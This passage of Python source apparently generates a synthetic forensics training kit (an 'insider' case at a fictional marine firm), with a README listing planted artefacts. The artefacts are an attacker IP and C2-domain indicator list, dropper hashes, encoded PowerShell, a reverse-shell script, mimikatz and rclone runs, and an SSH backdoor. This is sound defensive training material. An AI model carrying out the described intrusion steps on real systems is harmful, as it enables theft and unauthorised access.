        "toolkit/$Recycle.Bin/S-1-5-21-1004/$IRCLONE.exe": recycle_i(r"C:\Users\jdoe\Downloads\rclone.exe",
                                                                     48_123_904, t0.replace(hour=22, minute=15)),
        "toolkit/layered.txt": layered + "\n",
        "toolkit/timestamps.txt": "# decode each with: mihx01 tools time <value>\n"
                                  f"{int(t0.timestamp())}\n{_filetime(t0)}\n0x{int(t0.timestamp()):08x}\n"
                                  f"{(t0 - datetime(2001, 1, 1, tzinfo=timezone.utc)).total_seconds():.0f}\n",
    }


def _rot13(b: bytes) -> bytes:
    return b.translate(bytes.maketrans(b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                                       b"NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm"))


# =============================================================== build
def build(out: str | Path, force: bool = False) -> dict[str, Path]:
    """Write the practice evidence kit. Returns a map of name -> path."""
    root = Path(out).expanduser()
    if root.exists() and any(root.iterdir()) and not force:
        raise FileExistsError(f"{root} is not empty (use --force to overwrite the practice files)")
    dirs = {n: root / n for n in ("disk", "files", "windows", "usb", "linux", "browser", "memory", "hunting")}
    for p in dirs.values():
        p.mkdir(parents=True, exist_ok=True)
    w = {}

    def put(rel: str, data: bytes | str) -> Path:
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        (p.write_text(data, encoding="utf-8") if isinstance(data, str) else p.write_bytes(data))
        w[rel] = p
        return p

    put("disk/usb-stick.dd", usb_image())
    updater = fake_exe("updater")
    put("files/updater.exe", updater)
    put("files/hull-render.png", png_bytes(90) + zip_bytes({"designs/hull-v2-specs.txt": f"beam 11.2m draft 2.9m {FLAG}\n"}))
    put("files/invoice-0314.pdf", pdf_bytes("Invoice 0314 - Kestrel Marine") + b"Rar!\x1a\x07\x00" + b"\x00" * 7
        + b"hidden-payload " * 40)
    put("files/team-photo.jpg", jpeg_bytes())
    put("files/logo.png", png_bytes(200))
    put("files/readme.txt", "Nothing hidden here. A control file for comparison.\n")
    sha1 = hashlib.sha1(updater).hexdigest()
    for name, text in windows_csvs(sha1).items():
        put(f"windows/{name}", "\ufeff" + text)
    put("usb/setupapi.dev.log", SETUPAPI)
    put("usb/explorer-strings.bin", b"\x00" * 16 + f"E:\\ {USB_SERIAL} Kingston".encode("utf-16-le") + b"\x00" * 16)
    put("linux/auth.log", auth_log())
    chrome = root / "browser" / "chrome" / "History"
    chrome.parent.mkdir(parents=True, exist_ok=True)
    chrome.unlink(missing_ok=True)
    chrome_history(chrome)
    w["browser/chrome/History"] = chrome
    ff = root / "browser" / "firefox" / "places.sqlite"
    ff.parent.mkdir(parents=True, exist_ok=True)
    ff.unlink(missing_ok=True)
    firefox_places(ff)
    w["browser/firefox/places.sqlite"] = ff
    put("memory/km-ws042.mem", memory_image())
    put("hunting/indicators.txt", "# one literal per line\n" + "\n".join([FLAG, ATTACKER_IP, "update-check.example",
                                                                         USB_SERIAL]) + "\n")
    put("hunting/known-bad.txt", f"# practice known-bad set (sha256 and sha1)\n"
        f"{hashlib.sha256(updater).hexdigest()}  practice-dropper updater.exe\n{sha1}  practice-dropper updater.exe\n")
    logo = png_bytes(200)
    put("hunting/known-good.csv", '"SHA-1","MD5","FileName"\n'
        f'"{hashlib.sha1(logo).hexdigest().upper()}","{hashlib.md5(logo).hexdigest().upper()}","logo.png"\n')
    put("hunting/practice.yar", YARA_RULES)
    put("hunting/custom-rules.json", json.dumps(CUSTOM_RULES, indent=2) + "\n")
    for rel, data in auto_files().items():
        put(rel, data)
    for rel, data in toolkit_files().items():
        put(rel, data)
    put("README.md", PRACTICE_README)
    return w


EVIDENCE = [  # (relative path, kind, time zone, label)
    ("disk/usb-stick.dd", "disk", "UTC", "USB stick (Kingston)"),
    ("memory/km-ws042.mem", "memory", "UTC", "KM-WS042 RAM"),
    ("usb/setupapi.dev.log", "registry", "Europe/Brussels", "setupapi.dev.log"),
    ("linux/auth.log", "logs", "UTC", "km-filesrv01 auth.log"),
    ("browser/chrome/History", "browser", "UTC", "Chrome History (jdoe)"),
]


def practice_case(out: str | Path, investigator: str = "Practice analyst", force: bool = False) -> Path:
    """Build the kit and a case at <out>/case with the main evidence registered."""
    from .core.case import Case
    root = Path(out).expanduser()
    build(root, force=force)
    case_dir = root / "case"
    if (case_dir / "case.db").exists():
        if not force:
            raise FileExistsError(f"{case_dir} already holds a case")
        import shutil
        shutil.rmtree(case_dir)
    Case.create(case_dir, "Practice: Kestrel Marine insider", investigator,
                "Synthetic training case generated by mihx01 samples").close()
    with Case(case_dir) as c:
        for rel, kind, tz, label in EVIDENCE:
            c.add_evidence(root / rel, kind, label=label, source_tz=tz)
    return case_dir


PRACTICE_README = f"""# Practice evidence: Kestrel Marine

Everything here is synthetic, small and safe. The company, people, IP addresses
(RFC 5737 documentation ranges) and domains (`.example`) are fictional, and
`files/updater.exe` only looks like a program; it is not executable.

**The story.** On 14 March 2026 an employee (`jdoe`) on workstation KM-WS042 creates a
hidden admin account, downloads an "updater" that is really a dropper, scans the
network, copies hull designs to a Kingston USB stick that carries a hidden volume, and
clears the Security log. The same night someone brute-forces SSH on the Linux file
server KM-FILESRV01 and installs a backdoor account.

| Folder | What is planted | Try it with |
|---|---|---|
| `disk/usb-stick.dd` | MBR with 2 FAT12 partitions, a **hidden FAT12 volume** in the gap, a **deleted file**, text in **file slack** | `mihx01 disk analyze` |
| `files/` | PNG with a **ZIP appended**, PDF with a **RAR appended**, clean controls, a fake dropper | `mihx01 hidden scan`, `mihx01 hashset scan`, `mihx01 yara scan` |
| `windows/` | EZ tools CSVs: new admin account, failed-then-good logons, explicit creds to a server, service install, **log cleared**, nmap/mimikatz/rclone runs, download then run, **timestomped** file, LNK to `E:\\`, recycle bin | `mihx01 windows ingest` |
| `usb/` | `setupapi.dev.log` (local time Europe/Brussels) for serial `{USB_SERIAL}`, plus a UTF-16 mention | `mihx01 usb link` |
| `linux/auth.log` | SSH **brute force then success**, new user added to sudo, suspicious cron | `mihx01 logs ingest` |
| `browser/` | Chrome History (search, download of the dropper, paste site), Firefox places | `mihx01 browser ingest` |
| `memory/km-ws042.mem` | 2 MiB of noise with an **encoded PowerShell** command, the C2 host, the flag in ASCII and UTF-16 | `mihx01 ioc search` |
| `hunting/` | indicators, known-bad and known-good hash sets, YARA rules, custom detection rules | `mihx01 ioc / hashset / yara / rules` |
| `toolkit/` | `unallocated.bin` with **deleted JPEG, PNG, PDF and ZIP** to carve, two **LNK** shortcuts pointing at a USB stick, two **Recycle Bin** records, a **layered** encoding, timestamps to decode | `mihx01 tools …` (Toolkit pages) |
| `auto/` | GIF with a **comment + appended ZIP**, PNG with an **LSB message**, phishing **e-mail** with a zipped encoded PowerShell, gzipped **reverse-shell** script, **XOR**-hidden ZIP, **pcap** (DNS + download), base64 file | `mihx01 auto` (Auto-analyse page) |

The full walkthrough with exact commands and the expected result of each step is in
`docs/GUIDE.md` of the project (section "Practice case").
"""
